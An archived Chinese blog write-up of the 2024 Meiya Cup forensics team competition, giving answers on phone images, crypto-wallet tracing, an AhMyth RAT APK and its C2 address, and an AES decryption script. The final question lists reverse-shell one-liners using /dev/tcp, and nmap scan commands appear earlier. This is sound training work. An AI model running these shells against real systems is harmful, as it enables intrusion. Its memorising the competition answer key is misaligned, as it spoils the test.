---
title: 2024美亚杯团体赛-SeeU-Sec
author: w3nx1z1
blog_name: w3nx1z1
blog_url: https://w3nx1z1.github.io/
source_url: https://w3nx1z1.github.io/posts/a03193dd.html
published_at: '2024-11-13'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- w3nx1z1
summary: 时光荏苒，白驹过隙，今年——2024年w3nx1z1、qui1t和tianya三位师傅终于迎来了他们的第三届美亚杯，不出意外的话，这是他们第三次参加美亚杯同时也是大学四年里最后一次参加美亚杯。在下午等待团体赛检材挂载密码发布时，w3nx1z1师傅还打趣到：”今年能整个二等奖就行啦哈哈哈“。要不是经过四个小时紧张刺激的战...
license: 版权归原作者所有
content_hash: sha256:10986d6faa4ddc322fbdab7b22e82af54b72cfbac6453184300272328f393634
---

> **原文标题**：2024美亚杯团体赛-SeeU-Sec
> **作者 / 博客**：w3nx1z1（[w3nx1z1](https://w3nx1z1.github.io/)）
> **原文链接**：<https://w3nx1z1.github.io/posts/a03193dd.html>
> **发布日期**：2024-11-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

时光荏苒，白驹过隙，今年——2024年w3nx1z1、qui1t和tianya三位师傅终于迎来了他们的第三届美亚杯，不出意外的话，这是他们第三次参加美亚杯同时也是大学四年里最后一次参加美亚杯。在下午等待团体赛检材挂载密码发布时，w3nx1z1师傅还打趣到：”今年能整个二等奖就行啦哈哈哈“。要不是经过四个小时紧张刺激的战斗之后，发现由三位师傅组成的SeeUsec战队拿下了线上学生组第一名，他们差点就信了。

每年美亚杯的题目质量都很高，但是今年的题目似乎做起来意外的比较顺手。下面是三位师傅简单整理的一份团体赛WP，欢迎师傅们来交流指正。

（注：本wp只是三位师傅个人的见解，仅作学习交流用，不代表正确答案，非官方wp，如果有写的不准确的地方师傅们轻喷。）

![](./images/01.webp)

1. [填空题]在个人赛的最后一部分,你对David的数字设备进行了取证检查,发现他与一名成员Alice有可疑的沟通。你现在分析Alice 的手机。 参考Alice_Mobile.bin,Alice所使用的手机网络运营商公司的名称是什么? (答案格式: 请用大写英文字母作答 ，无须留空白) (1分)

`CSL`

找到IMSI，前5位对应移动运营商的名称

![](./images/02.webp)

![](./images/03.webp)

搜索spn也找到了

![](./images/04.webp)

- [填空题]

参考Alice_Mobile.bin,Alice 所使用的谷歌电子邮件地址是? (答案格式: 请用小写英文字母作答,例如:[abc@google.com](mailto:abc@google.com)) (2分)

`alicecutter94@gmail.com`

![](./images/05.webp)

- [单选题]

参考Alice_Mobile.bin,谁向Alice发送了一个含有个人资料的xlsx文件? (1分)

> A. David
> B. John
> C. Ben
> D. Amy
> E. Harry

`B`

![](./images/06.webp)

![](./images/07.webp)

- [填空题]承上题,参考Alice_Mobile.bin,该文件以MD5计算的哈希值是? (答案格式: 请用大写英文字母作答和用阿拉伯数字回答) (1分)

`5457D5A68673B8D093D7666D515CCCB2`

导出文件计算一下即可

![](./images/08.webp)

- [单选题]参考Alice_Mobile.bin, Alice于Facebook(脸书)所建立的群组? (1分)

> A. 大学生炒散搵工群
>
> B. 最全面搵工推介
>
> C. 全港笋工好工推介2024
>
> D. 搵工全职兼职
>
> E. 搵工WhatsApp群

```
C
```

在和zhangwei的WhatsApp聊天记录中找到

![](./images/09.webp)

- [单选题]参考Alice_Mobile.bin, Alice在2024年8月15日于哪个地铁站和”客服人员”相约见面? (2分)

> A. Chai Wan
>
> B. Tai Koo
>
> C. Wan Chai
>
> D. Central
>
> E. Mong Kok

`C`

直接搜索

![](./images/10.webp)

- [填空题]参考Alice_Mobile.bin,受骗女子欧凯被指示将虚拟货币转到哪个钱包地址? (答案格式: 大写英文字母, 小写英文字母及阿拉伯数字混合组成,例如: 0xDasdGJHI34twebGHJK2354YU34h) (2分)

`0xdA9AE5b1bA2F404D0490dcd18a5C2247866FD148`

![](./images/11.webp)

![](./images/12.webp)

- [单选题]参考Alice_Mobile.bin, Alice指示”客服人员”使用什么交通工具离开香港? (1分)

> A. 火车
>
> B. 私家车
>
> C. 飞机
>
> D. 船
>
> E. 货柜车

`D`

翻到群聊的最后就是

这个题目和最后的128-130题有关联

![](./images/13.webp)

- [填空题]参考Alice_Mobile.bin,客服人员”ZHANG WEI”的银行卡号是多少? (答案格式:用阿拉伯数字回答, 例如: 54613165456431) (2分)

`62123465678987654321`

zhangwei是alice在whatsapp中的联系人

![](./images/14.webp)

- [单选题]

参考Alice_Mobile.bin,Alice总共在脸书(FACEBOOK)上发布了多少张照片? (2分)

> A. 1
>
> B. 3
>
> C. 5
>
> D. 7
>
> E. 9

- [填空题]

参考Alice_Mobile.bin,应用程序WhatsApp的数据库 (database) 内, 哪个message_type代表发送的内容是表情包 (Sticker)? (答案格式:用阿拉伯数字回答) (3分)

- [填空题]参考Alice_Mobile.bin,在Alice手机中,哪一个数据库(Database)记录了照片的数据? (答案格式:只需使用全部大写回答, 例如:ABC.DB) (2分)

`EXTERMAL.DB`

找张图片跳转到源文件，注意大写

![](./images/15.webp)

![](./images/16.webp)

- [填空题]承上题,参考Alice_Mobile.bin,该文件的最后修改日期和时间 (Last Modified Time) 是? (答案格式:YYYY-MM-DD HH:MM:SS) (2分)

`2024-08-30 17:28:29`

同上题图

- [单选题]从Alice的手机中发现,她一直与一名叫John的成员保持联系,你接着分析John的手机｡ 参考John_Smartphone_itunebackup.zip, 备份密码是「1234」, 回答以下题目: 在WhatsApp通讯软件内「三五成群」群组于什么时间创建? (2分)

> A. 2024-08-29 17:44:38
>
> B. 2024-07-25 15:22:09
>
> C. 2024-07-30 12:45:50
>
> D. 2024-07-30 16:15:34

```
C
```

使用给的密码1234来解密ios备份分析后能在群聊消息里面找到建群时间

![](./images/17.webp)

- [单选题]参考John_Smartphone_itunebackup.zip,照片IMG_007 的创建日期时间是? (2分)

> A. 2024年8月14日星期三下午02:54
>
> B. 2024年9月02日星期三下午12:54
>
> C. 2024年8月14日星期三下午12:54
>
> D. 2024年8月16日星期五下午12:54

```
C
```

图片中搜索IMG找到目标图片

![](./images/18.webp)

- [单选题]参考John_Smartphone_itunebackup.zip,John曾使用什么通讯软件联系Ben? (2分)

> A. Reddit
>
> B. WhatsApp
>
> C. WeChat
>
> D. Line

```
B
```

在取出来的聊天软件分析结果中找通讯录 在whatsapp中找到名为Ben的联系人

![](./images/19.webp)

- [填空题]参考John_Smartphone_itunebackup.zip,于“三五成群”群中, 电子表格文件”Personal_data.xlsx”是由哪一个电话号码发送到该群组的? (答案格式:只需要用阿拉伯数字回答,包含国际电话区号和电话号码,例如:85290001111) (2分)

```
85269711024
```

直接查看文件信息

![](./images/20.webp)

- [单选题]

他与一个叫Ben的人有可疑的沟通｡你接着分析Ben的手机｡ 参考BeniPhone.zip,根据 Ben 手机内通讯软件的记录,”This is a RAT APK that allows us to control Android devices remotely, enabling data access, monitoring and manipulation through an interface”是在什么时间接收或发出的? (1分)

> A. 由 Ben 于 2024-08-02 16:17:07 接收
>
> B. 由 Ben 于 2024-08-05 15:53:37 发出
>
> C. 由 Ben 于 2024-08-05 16:58:12 接收
>
> D. 由 Ben 于 2024-08-05 17:22:47 发出

`B`

Ben和John的聊天记录，按理来说John手机上应该也有，搜一下试试

![](./images/21.webp)

- [单选题]参考BeniPhone.zip,根据 Ben 手机内的照片记录,”IMG_0011.PNG”是通过哪种方式生成的? (2分)

> A. 从互联网下载
>
> B. 手机拍摄
>
> C. 手机截图
>
> D. 以上皆不是

```
C
```

直接在Ben的iPhone手机文件夹中找到这张图片 判断是手机截图

![](./images/22.webp)

- [单选题]你发现了该犯罪团伙似乎有一个共同的聊天群,其中包含有关可疑资本管理(与虚拟货币相关)的更多线索｡ 参考该聊天群组对话分析,John,David及Alice筹集资金的目的是什么? (1分)

> A. 建立一个网站给人投资虚拟货币
>
> B. 建立一个网站用作行骗
>
> C. 创建虚拟货币钱包用作洗黑钱
>
> D. 写一个Android (APK)应用程序包用作沟通

共同聊天群就是“三五成群”

这个题目主要就是翻一下他们的聊天记录，团伙确实建立了一个网站用于行骗，但是分析下来感觉C可能性更高

![](./images/23.webp)

![](./images/24.webp)

![](./images/25.webp)

赛后师傅们分享的时候也有提到网站搭建在筹集资金之前

![](./images/26.webp)

- [单选题]

参考該聊天群对话、David,Emma與Clara 的对话及IDFC的交易记录分析,哪一个虚拟货币地址储存John,David及Alice所筹集的IDFC? (3分)

> A. 0xe90ad3f80e39e83b533eef3ed23c641ec51089c6
>
> B. 0x04d079c7ace663bbe1d2c201072d63b036d16ccd
>
> C. 0x10a4f01b80203591ccee76081a4489ae1cd1281c
>
> D. 0x8155c0b8a0c95424f433d8ab6342086f0433e6c4

![](./images/27.webp)

在个人赛David的电脑中有个记录有虚拟货币交易记录的表格

![](./images/28.webp)

所以交易应该在14号左右

![](./images/29.webp)

但是我们发现04、10、e9都有转入记录，我认为，04位置存储的代币最多，且e9有转出给04，可能是一个中转节点，因此我选择B

![](./images/30.webp)

或者去比特币浏览器里查找也是可以的

注意：交易记录和链上的实际交易记录不符

`B`

- [单选题]参考Alice_Mobile.bin,Alice 总共使用了多少个虚拟货币地址直接接收受害人的IDFC? (2分)

> A. 1
>
> B. 3
>
> C. 6
>
> D. 7

从客服群里搜`0x`

![](./images/31.webp)

![](./images/32.webp)

![](./images/33.webp)

![](./images/34.webp)

- [多选题]參考David_Laptop.e01內找到的IDFC交易记录,在收取受害人的IDFC后,它之后会再流向哪些虚拟货币地址? (2分)

> A. 0xb2e3dbea311511ec5bda3e85e061f15366f888a6
>
> B. 0x70544880875fe907cee383873ca58da23378caa5
>
> C. 0x152c90200be61a540875f2a752c328bd19dbfb87
>
> D. 0x59eb2c55eefdd4d8af2886c9fd8fc6f465c3e220

![](./images/35.webp)

做个图一目了然，地址为了好记只取前两位

对于b2节点，我们从时间上可以发现，10节点的代币是筹集资金的时候传进去的，和诈骗无关

![](./images/36.webp)

且在Alice手机的聊天记录中有三个收钱账户存在，和上图交易记录对应

显然是BCD

- [单选题]承上题,上述IDFC去到那些地址后,谁掌管这些IDFC? (提示:分析IDFC的交易记录及个人赛所搜集的证据) (2分)

> A. Alice (回復種子：pumpkin fold behind captain shoulder demand print hospital like smoke gate weird)
>
> B. Ben (回復種子：wrap muscle rhythm stamp bundle zebra gorilla shuffle common tattoo ginger awake)
>
> C. John (回復種子：abandon among anxiety pizza evidence face quiz ripple nerve pact nasty unveil)
>
> D. David (回復種子：stock avocado grab clay light sadness segment ancient toe talk elder oil)

![](./images/37.webp)

D

- [单选题]2024年9月,Tom Victor带同其秘书Amy来到警署报案,称其秘书被骗子用人工智能视频在2024年8月29日早上骗去10,000,000 IDFC,请找出该交易的交易哈希(Transaction Hash) ? (2分)

> A. 0x04dcfbb681e125076c7f3c79ddee7e2b4859881ad031e90cf7fc251a483dd92d
>
> B. :0x04dcfbb681e125076c7f3c79ddee7e2b4859881ad031e90cf7fc251a4835792a
>
> C. 0x04dcfbb681e125076c7f3c79ddee7e2b4859881ad031e90cf7fc251a4835792d
>
> D. 0x04dcfbb681e125076c7f3c79ddee7e2b4859881ad031e90cf7fc251a4835792c

![](./images/38.webp)

最后一条转账记录的交易hash

这里我发现所有的资金都是从72节点起步的，可能出题的时候不想弄得太过复杂，仿的有漏洞，因此这个交易记录看看就好

0x04dcfbb681e125076c7f3c79ddee7e2b4859881ad031e90cf7fc251a4835792d

- [多选题]就現時搜集到的證據、David_Laptop_64GB.e01内的资料及IDFC的资金流分析，下列哪些虚擬货币地址是最終诈骗集团儲存犯罪所得的地址? (3分)

> A. 0x63a8ba1df0404ee41f7c6af8efd2f54006f32042
>
> B. 0xe90ad3f80e39e83b533eef3ed23c641ec51089c6
>
> C. 0x10a4f01b80203591ccee76081a4489ae1cd1281c
>
> D. 0x90f73497e4446f6cf9881213c32d6af66d799fe5

![](./images/39.webp)

综合分析，63，90为犯罪所得

## APK部分

~~太好了，是只有java层的ezre，我们有救了(bushi)~~

- [单选题]你现在查看Ben的笔记本电脑,并发现了 APK 文件｡ 一般而言,APK 的关键组成部分是什么? (3分)

> A. AndroidManifest.xml, classes.dex, resources.arsc, res/
>
> B. AndroidManifest.xml, META-INF/, res/, assets/
>
> C. classes.dex, lib/, AndroidManifest.xml, META-INF/
>
> D. res/, assets/, AndroidManifest.xml, classes.dex

`A`

基础知识

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, 这个 APK 没有 classes.dex 文件,而是有 smali 文件,以下哪一个陈述是正确的? (3分)

> A. 这是一个經過反向工程製作的 APK
>
> B. 该 APK 已损坏
>
> C. 文件结构不完整
>
> D. APK 包含加密代码

`A`

smali文件是 Android Dalvik 字节码的汇编代码，它们是由classes.dex反编译得到的

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, Ben 使用了哪个工具包生成恶意APK 以控制受害者的设备? (1分)

> A. Metasploit
>
> B. SpyNote
>
> C. QuasarRAT
>
> D. AhMyth

`D`

jdax反编译之后全局搜索，只有AhMyth

![](./images/40.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk,确认哪个 .xml 文件被特别添加为主活动(activity_main)的布局文件? (3分)

> A. activity_main.xml
>
> B. main_activity.xml
>
> C. main.xml
>
> D. Thisismain.xml

`D`

`MainActivity`类的`onCreate`方法设置了布局文件，通过`setContentView(R.layout.Thisismain)`方法调用来指定的，表明`Thisismain`是一个布局文件的资源ID

![](./images/41.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, 确认被指定为主活动层(activity main layer) .xml 文件的公共 ID? (3分)

> A. 0x7f040000
>
> B. 0x7f050000
>
> C. 0x7f060000
>
> D. 0x7f070000

承上题，全局搜索`thisismain`

![](./images/42.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk,确认应用程序没有要求的权限? (3分)

> A. android.permission.READ_CONTACTS
>
> B. android.permission.USE_FINGERPRINT
>
> C. android.permission.WRITE_CALENDAR
>
> D. android.permission.ACCESS_FINE_LOCATION

一开的思路是直接去搜，但是BC选项都不吻合。

其中C选项相关在apk中只找到了`android.permission.READ_CALENDAR`

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk,ahmyth/mine/king/ahmyth/ 文件夹下的 b.smali 文件的主要功能是什么? (3分)

> A. 管理网络连接
>
> B. 处理相机操作并捕捉图像
>
> C. 管理应用程序设置
>
> D. 处理数据库操作

`B`

跳转到`b.smali`，满篇都是camera

![](./images/43.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk,在 ahmyth/mine/king/ahmyth/ 文件夹下的 b.smali 文件中,字节数组(Byte Array)在发送到服务器之前执行了哪一系列操作,最终的图像格式是? (3分)

> A. 字节数组被译码、加密、转换为 PNG 格式,并发送到服务器
>
> B. 字节数组被译码、压缩成 JPEG 格式,并封装到 JSONObject 中再发送到服务器
>
> C. 字节数组被编码为 String,压缩成 BMP 格式,转换为字节数组并发送
>
> D. 字节数组被编码为 String,压缩成 JPEG 格式,转换为字节数组并发送

`B`

相关代码在`e`方法里面

![](./images/44.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, 在 ahmyth/mine/king/ahmyth/ 文件夹下的b.smali文件中,图像在发送到服务器時的压缩比率是多少? (6分)

> A. 50%
>
> B. 30%
>
> C. 20%
>
> D. 10%

同上题图

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk,在 ahmyth/mine/king/ahmyth/ 文件夹下的 ConnectionManager.smali 中,sendReq method 的目的是什么? (6分)

> A. C2 服务器向受感染的设备发送请求
>
> B. 处理用户接口的更新
>
> C. 建立到 C2 服务器的网络连接
>
> D. 管理应用程序设置

`C`

`sendReq` 方法获取一个 `b.a.b.e` 类型的对象，并注册了两个事件处理器：

- 处理 “ping” 事件的 `b` 类实例
- 处理 “order” 事件的 `c` 类实例

![](./images/45.webp)

- [单选题]承上题,参考Ben_Laptop.zip内的Joshe Investment.apk,C2服务器的 IP 地址及端口号? (6分)

> A. IP:192.168.1.1:8080
>
> B. IP:10.0.0.1:80
>
> C. IP:172.16.0.1:443
>
> D. IP:59.152.211.11:4444

`D`

首先排除法：

ABC属于三个常见的私有IP地址范围内，这三个地址被保留用于局域网中的私有网络，不会在互联网中路由，排除就可以直接得到答案

其次静态分析：

结合上一问`sendReq` 方法中获取了 `b.a.b.e` 类型的对象，很可能是一个网络连接对象

![](./images/46.webp)

跟进到e类发现了一段base64解码

![](./images/47.webp)

解码可得

![](./images/48.webp)

最后是尝试抓包，使用沙箱研判也可以得到

![](./images/49.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, ahmyth/mine/king/ahmyth/ 文件夹下的 g.smali 文件中,MediaRecorder 被初始化用于录音｡如果 setAudioSource() 方法使用了错误的参数,会发生什么,且这将如何影响录音过程的功能? (6分)

> A. 应用将以默认设置继续录音,但音质可能会降低
>
> B. MediaRecorder 会抛出 IllegalStateException,并阻止录音的开始
>
> C. 录音将继续,但文件格式将与指定的输出格式不兼容
>
> D. 应用只会在调用 start() 方法后由于无效的音频编码而崩溃

`B`

`setAudioSource()` 方法用于设置音频源，该方法需要传递一个有效的音频源常量。

如果 `setAudioSource()` 传入了错误的参数，`MediaRecorder` 将无法正确初始化，通常会导致抛出一个异常。

![](./images/50.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, ahmyth/mine/king/ahmyth/ 文件夹下的 g.smali 文件中,TimerTask 用于在启动 MediaRecorder 后调度动作｡TimerTask 在这个过程中有什么作用? (6分)

> A. 它以设定的间隔暂停录音,以更好地管理资源
>
> B. 它通过在设定的间隔调整录音参数来提高音质
>
> C. 它定期压缩录制的音讯文件以节省存储空间
>
> D. 它监控录音时长,并根据录音时间安排事件

`D`

`TimerTask` 的具体实现类是 `g.a`，用于在定时任务触发时执行一些清理操作。

![](./images/51.webp)

当 `TimerTask` 的定时任务触发时会停止并释放 `MediaRecorder`，然后处理录制的文件。

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, 在 ahmyth/mine/king/ahmyth/ 文件夹下的 h.smali 文件中,method a() 和method b() 的主要功能有什么区别? (6分)

> A. Method a() 是检索存储在设备上的联系人清单并将其格式化为 JSONArray,而 method b() 是从被入侵的设备向联系人发送消息
>
> B. Method a() 是收集收件箱中的所有 SMS 短信,而 method b() 是利用被入侵的设备发送 SMS 短信
>
> C. Method a() 是向指定的电话号码发送包含自定义消息内容的 SMS 短信,method b() 是接收发送确认
>
> D. Method a() 是从设备中检索 MMS 短信,而 method b() 是使用被入侵的设备发送 MMS 短信

`B`

首先**Method `a()`：**

通过 `ContentResolver` 访问设备的短信收件箱 (`content://sms/inbox`)并使用 `Cursor` 查询短信记录。

使用 `while (query.moveToNext())` 遍历查询结果。对于每条短信记录，提取发件人号码 (`address`) 和短信内容 (`body`)。

其次**Method `b(String str, String str2)`**:

使用 `SmsManager` 的 `sendTextMessage` 方法发送短信

总之就是一个收一个发

![](./images/52.webp)

- [单选题]参考Ben_Laptop.zip内的Joshe Investment.apk, 在 ahmyth/mine/king/ahmyth/ 文件夹下的 h.smali 文件中,method b() 需要哪些参数? (6分)

> A. method b() 请求两个字符串参数, 联系人姓名和联系人号码
>
> B. method b() 请求一个文件路径的字符串参数和一个数据内容的字符串参数
>
> C. method b() 请求一个 URL 的字符串参数和一个负载数据的字符串参数
>
> D. method b() 请求两个字符串参数, 接收者的电话号码和消息内容

`D`

考的基础知识

smsManager.sendTextMessage(destinationAddress, scAddress, text, sentIntent, deliveryIntent)

- destinationAddress: 收件人号码
- scAddress: 短信中心服务号码, 这里设置为null
- text: 发送内容
- sentIntent: 发送短信结果状态信号(是否成功发送),new 一个Intent , 操作系统接收到信号后将广播这个Intent.此过程为异步.
- deliveryIntent: 对方接收状态信号(是否已成功接收).

## 加密脚本部分

- [单选题]在分析Ben的笔记本电脑时,你从调查人员那里获得了以下信息：在对一名被捕的犯罪集团成员进行审问时获得的情报显示,Ben对John心怀怨恨,因为John扣留了Ben的犯罪收益份额｡因此,Ben加密了John的机密文件夹,以限制他的访问｡ 参考Ben_Laptop.zip,解密secretExcel.encrypted的第一步应该是什么? (2分)

> A. 生成新的随机密钥
>
> B. 打开加密文件并读取文件的前 16 个字节
>
> C. 压缩加密档
>
> D. 删除加密档

```
B
```

首先要找一下题目说的secretExcel.encrypted文件

![](./images/53.webp)

在桌面的Personal Data文件夹中 找三个一个是题目提到的被加密的文件 一个是加密脚本 一个是密钥文件

先看一下加密脚本

```
import os
import sys
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import PBKDF2
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

def encrypt_file(file_path, password):
    salt = get_random_bytes(32)

    key = PBKDF2(password, salt, dkLen=32, count=100000000)

    file_path = os.path.abspath(file_path)

    output_dir = os.path.dirname(file_path)
    folder_name = os.path.splitext(os.path.basename(file_path))[0]
    encrypted_path = os.path.join(output_dir, f"{folder_name}.encrypted")

    os.makedirs(os.path.dirname(encrypted_path), exist_ok=True)

    with open(file_path, 'rb') as f_in, open(encrypted_path, 'wb') as f_out:
        data = f_in.read()
        cipher = AES.new(key, AES.MODE_CBC)

        f_out.write(cipher.iv)
        f_out.write(salt)

        encrypted_data = cipher.encrypt(pad(data, AES.block_size))
        f_out.write(encrypted_data)

    print(f"File encrypted successfully: {encrypted_path}")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python encrypt.py <file_path> <password>")
        sys.exit(1)

    file_path = sys.argv[1]
    password = sys.argv[2]

    encrypt_file(file_path, password)
```

关键的解密步骤在于这里

![](./images/54.webp)

随机生成的16字节iv被放在了加密文件的前16字节 随机生成的32字节盐值放在了后面的32字节也就是加密文件的(17-48字节) 后面是读取源文件的内容 使用iv和盐值进行加密。因此解密的第一步应该是打开加密文件并读取文件的前 16 个字节

- [单选题]参考Ben_Laptop.zip,在加密文件secretExcel.encrypted中,初始向量 (Initial Vector) 的值是什么? (2分)

> A. 64f4e21c1e4cc3a60137da79e75bf973
>
> B. a6b7e84f91827c3d2a94bfed7b5ca9d1
>
> C. 3b29d2a46aab93bba07c6893d1b8e93a
>
> D. 7f8d9b2a14c5aef3786d12c4b6e2d4f9

```
A
```

使用010打开加密文件 前16字节就是iv

![](./images/55.png)

- [单选题]参考Ben_Laptop.zip,在加密文件secretExcel.encrypted中,盐值 (SALT) 是什么? (2分)

> A. 5d5ca840accf95169288de5bf85dacd7bb05ad888afac26efd05cc436c4a5424
>
> B. a3d9f0e4b7c8d5a9c2e7f0b3a5d7c6b1b8e7a2f9c3d1e4f5a6b9c0d7e1f2b4c8
>
> C. f2e1d0c9b8a7f6e5d4c3b2a1e8f7d6c5b4a3d2f1e0c9b8a7d6e5c4b3a2f1e0d9
>
> D. c7b6a5d4e3f2d1c0e9d8b7a6f5e4d3c2b1a0e9f8d7c6b5a4b3c2d1e0f9e8d7c6

```
A
```

按照第42题分析 第17-第48字节是盐值

![](./images/56.png)

- [单选题]参考Ben_Laptop.zip,查看 ‘encrypt.py’代码,如果更改’PBKDF2’ 的 ‘count’ 参数会产生什么影响? (2分)

> A. 仅影响解密时所需的计算性能
>
> B. 仅影响加密的安全性
>
> C. 同时影响所需的计算性能和安全性
>
> D. 没有影响

```
C
```

PBKDF2函数被用来从密码和盐生成加密密钥。PBKDF2 函数的count参数指定了迭代次数，表示进行密码派生时对哈希函数的迭代次数，因此增加count参数的值会导致进行更多次数的哈希迭代，增加所需的计算机性能，同时增加迭代次数可以有效增加爆破的难度，提高加密的安全性。

- [单选题]参考Ben_Laptop.zip,根据分析及计算后,解密secrectExcel.encrypted所用的key具体值是什么? (3分)

> A:b’\xb2T\xc2\xb9\xb7wf9\x95Y\xcc)\xec\xff\x0e\xb6\xf6\x03\x92z\xc6\xe4\x11P\x07@\x94\xbcl\xfd\x95\xc5’;
> B:b’/T_\r\x1e\xb8\xe6_\xcd\x01\x95\xde\xb8\r\xb3\xb6\\nVp\xeb\xf1S\xb4m\xd6wH\xc4\xc8\xcf\xed’;
> C:b’\xea\x15\xf9\x05\x85\xe8h\x87\xc4\xf0O\x8a\xba1\x96\x05b\xf9\xa3g\xbaMm\xa4\t,\xe0Q\x87\x8e\xfb\x8c’;
> D:b’q!\xae2\x1fvo\xb6]\xfb\x1f\x8c\xe5\x18\x03\x0b\xcc\xc93\xf7/us\x8a\x1e;\xd2\xe3\x81\x05\xaa\x04’

```
D
```

这一行就是生成密钥的代码

```
key = PBKDF2(password, salt, dkLen=32, count=100000000)
```

password在同文件夹下的password.txt中

![](./images/57.webp)

```
from Crypto.Protocol.KDF import PBKDF2
password = "iwillnottellyouthepassworduntiligetthemoney"
salt = "5d5ca840accf95169288de5bf85dacd7bb05ad888afac26efd05cc436c4a5424"
salt = bytes.fromhex(salt)
key = PBKDF2(password, salt, dkLen=32, count=100000000)
print(key)
```

生成的时候需要将salt从16进制转为字节 得到原始密钥为

```
b'q!\xae2\x1fvo\xb6]\xfb\x1f\x8c\xe5\x18\x03\x0b\xcc\xc93\xf7/us\x8a\x1e;\xd2\xe3\x81\x05\xaa\x04'
```

- [单选题]参考Ben_Laptop.zip,解密后的 Excel 文件中,程琳的电话号码是什么? (3分)

> A. +852 106523728123
>
> B. +852 180300901529
>
> C. +60 243428690343
>
> D. +63 060940949159

```
A
```

写解密脚本解密加密的excel文件

```
import os
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt_file(file_path, key):
    with open(file_path, 'rb') as f_in:
        iv = f_in.read(16)
        salt = f_in.read(32)
        encrypted_data = f_in.read()

    cipher = AES.new(key, AES.MODE_CBC, iv)
    decrypted_data = unpad(cipher.decrypt(encrypted_data), AES.block_size)

    output_dir = os.path.dirname(file_path)
    folder_name = os.path.splitext(os.path.basename(file_path))[0]
    decrypted_path = os.path.join(output_dir, f"{folder_name}_decrypted.xlsx")

    with open(decrypted_path, 'wb') as f_out:
        f_out.write(decrypted_data)

    print(f"File decrypted successfully: {decrypted_path}")

if __name__ == "__main__":
    encrypted_file_path = 'secretExcel.encrypted'
    key = b'q!\xae2\x1fvo\xb6]\xfb\x1f\x8c\xe5\x18\x03\x0b\xcc\xc93\xf7/us\x8a\x1e;\xd2\xe3\x81\x05\xaa\x04'

    decrypt_file(encrypted_file_path, key)
```

![](./images/58.webp)

- [填空题]参考Ben_Laptop.zip,解密后的 Excel 文件中,周亮的ID/Passport Number是什么? (提示：只需使用阿拉伯数字回答) (3分)

```
510800196504216464
```

![](./images/59.webp)

## 网络安全知识部分

- [单选题]根据可能难以破解的加密,你意识到Ben对黑客技术有深入的了解｡请回答以下问题,以便了解Ben的运作｡ Ben想要有效地搜索信息｡他可以使用以下哪个Google高级搜索运算符来搜索某个特定网站? (2分)

> A. [related:]
>
> B. [inurl:]
>
> C. [site:]
>
> D. [info:]

```
C
```

- [单选题]参考材料1.pdf,Ben试图入侵一个系统,他尝试在系统中打开HTTP服务器｡ 使用Python内置的http.server模块启动基本HTTP服务器的命令是什么,以便攻击者从目标机器下载文件? (1分)

> A. python3 -m http.server9000
>
> B. python3 -a http.server9000
>
> C. python3 -r http.server9000
>
> D. python3 -m http.server8000

```
A
```

查看1.pdf 看到端口是9000

![](./images/60.webp)

- [单选题]参考材料2.pdf,Ben准备了几个用于黑客攻击的脚本,这段代码的攻击目的是什么? (4分)

> A. 拒绝服务
>
> B. 缓冲区溢出
>
> C. 建立反向 shell
>
> D. 勒索软件

```
B
```

看到

![](./images/61.webp)

需要268字节来填充缓冲区 判断为缓冲区溢出

- [单选题]Ben准备了几个用于黑客攻击的脚本｡参考材料3.pdf,他采用了什么技术来保护代码? (2分)

> A. 加密
>
> B. 代码混淆
>
> C. 隐写术
>
> D. 编译

```
B
```

![](./images/62.webp)

一眼php混淆

- [单选题]参考材料4.pdf,他利用了什么方法来获取反弹shell(Reverse shell)? (2分)

> A. 中间人攻击
>
> B. 暴力破解
>
> C. 缓冲区溢出
>
> D. 文件上传

```
D
```

看到url里面的uploads路径 判断为文件上传来反弹shell

![](./images/63.webp)

- [单选题]参考1.pcap,Ben使用了哪些命令来扫描目标机器（提示:Ubuntu）? i) arp-scan -l ii) nmap -p1-65535 -sV -sC -O iii) nmap -Sx iv) nmap -sS (4分)

> A. i&ii
>
> B. ii&iii
>
> C. iii&iv
>
> D. 以上皆是

```
A
```

首先第三个是无效命令 所以BCD都不选 选A 在来看一下第二个的意思

```
扫描目标主机的所有端口（1-65535）。
尝试识别每个开放端口上运行的服务及其版本。
执行默认的安全脚本以发现潜在问题。
尝试识别目标主机的操作系统类型和版本
```

同时也在流量包1中找到大量arp的包 所以可能使用了命令1来扫描目标机器

![](./images/64.webp)

- [单选题]参考2.pcap,第56号数据包的代码功能是什么? (4分)

> A.
>
> 清除记录
>
> B.
>
> 拒绝服务
>
> C.
>
> 测试注入漏洞
>
> D.
>
> 反向外殼 (Reverse Shell)

```
D
```

在流量包2中看一下第56个包 追踪tcp流 在User-Agent中看到一个反弹shell的命令

![](./images/65.webp)

- [填空题]参考1.pcap,当Ben成功进入目标系统时,攻击者获取的账户? (答案格式:请使用小写英文字母作答) (4分)

```
root
```

直接在流量包1中追踪tcp流 翻到最后一个包 找到了攻击者成功拿到shell之后执行命令的内容

看到此时的用户是root

![](./images/66.webp)

- [单选题]Ben正在尝试入侵一个系统,并且他正在进行开源研究,他发现 nc -lvp 9000 将被用来连接到反弹shell (Reverse Shell),Ben将使用什么命令来创建反弹shell (Reverse Shell)?

i) 0<&196;exec 196<>/dev/tcp/10.10.10.10/9000;sh <&196 >&196 2>&196

ii) exec 5<>/dev/tcp/10.10.10.10/9000;cat <&5 | while read line; do $line 2>&5 >&5; done

iii) /bin/bash -i >& /dev/tcp/192.168.217.139/4444 0>&1

